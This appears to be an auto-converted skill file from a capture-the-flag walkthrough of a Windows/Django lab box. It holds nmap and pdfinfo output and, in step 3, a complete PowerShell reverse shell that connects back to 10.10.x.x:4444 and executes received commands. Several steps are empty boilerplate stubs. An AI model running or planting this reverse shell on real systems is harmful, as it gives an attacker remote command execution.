---
id: challenge-walkthrough-80cfc9
name: Walkthrough (fd0dd2)
description: 1,Recon I would like check the index page of the default port 80 http://university.htb/accounts/login/SDC/ This page gives us a way to login with digital certificate. So I guess there would be a target of exploitation, because of upload link. By using burp to catch the packet, we found it just like a normal way to upload files and nothing interesting. So let's try to register a valid account to find deeper target. There are two choice of account for us 1,student account After login to this account, we would be attractive by request Signed-Cret For this request, I think if we can get the valid 
category: misc
triggers: [walkthrough, encoding, ctf 11]
tools: [burpsuite, curl, python, file, pdfinfo]
artifacts: [.so, .pdf]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-6c415c3e8fae
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-6c415c3e8fae.json` (`TECH-2BF07F857B959865`)
**Source validation:** `imported`

## When to use

- Walkthrough
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 80/tcp open http nginx 1.24.0 |_http-server-header: nginx/1.24.0 |_http-title: Did not follow redirect to http://university.htb/ 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2024-10-30 10:16:06Z) 135/tcp open msrpc Microsoft Windows RPC 139/tcp open netbios-ssn Microsoft Windows netbios-ssn 389/tcp open ldap Microsoft Windows Active Directory LDAP (Domain: university.htb0., Site: Default-First-Site-Name) 445/tcp o

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
pdfinfo profile.pdf
Title:           University | wither Profile
Subject:
Keywords:
Author:
Creator:         (unspecified)
Producer:        xhtml2pdf 
CreationDate:    Tue Oct 29 15:58:11 2024 EDT
ModDate:         Tue Oct 29 15:58:11 2024 EDT
Custom Metadata: no
Metadata Stream: no
Tagged:          no
UserProperties:  no
Suspects:        no
Form:            none
JavaScript:      no
Pages:           1
Encrypted:       no
Page size:       595.276 x 841.89 pts (A4)
Page rot:        0
File size:       7554 bytes
Optimized:       no
PDF version:     1.4

xhtml2pdf
About
A library for converting HTML into PDFs using ReportLab
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** $client = New-Object System.Net.Sockets.TCPClient("10.10.x.x", 4444); $stream = $client.GetStream(); [byte[]]$buffer = 0..65535|%{0}; while(($i = $stream.Read($buffer, 0, $buffer.Length)) -ne 0) { $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($buffer,0, $i); $sendback = (iex $data 2>&1 | Out-String ); $sendback2 = $sendback + "PS " + (pwd).Path + "> "; $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2); $stream.Write($sendbyte,0,$sendbyte.Length); $stream.Flush() } $c

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: exploit

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: exploit

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
manage.py

#!/usr/bin/env python
"""Django's command-line utility for administrative tasks."""
import os
import sys

def main():
    """Run administrative tasks."""
    os.environ.setdefault('DJANGO_SETTINGS_MODULE', 'University.settings')
    try:
        from django.core.management import execute_from_command_line
    except ImportError as exc:
        raise ImportError(
            "Couldn't import Django. Are you sure it's installed and "
            "available on your PYTHONPATH environment variable? Did you "
            "forget to activate a virtual environment?"
        ) from exc
    execute_from_command_line(sys.argv)

if __name__ == '__main__':
    main()
```

## Placeholders to review

`EDT`, `DJANGO_SETTINGS_MODULE`, `PYTHONPATH`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
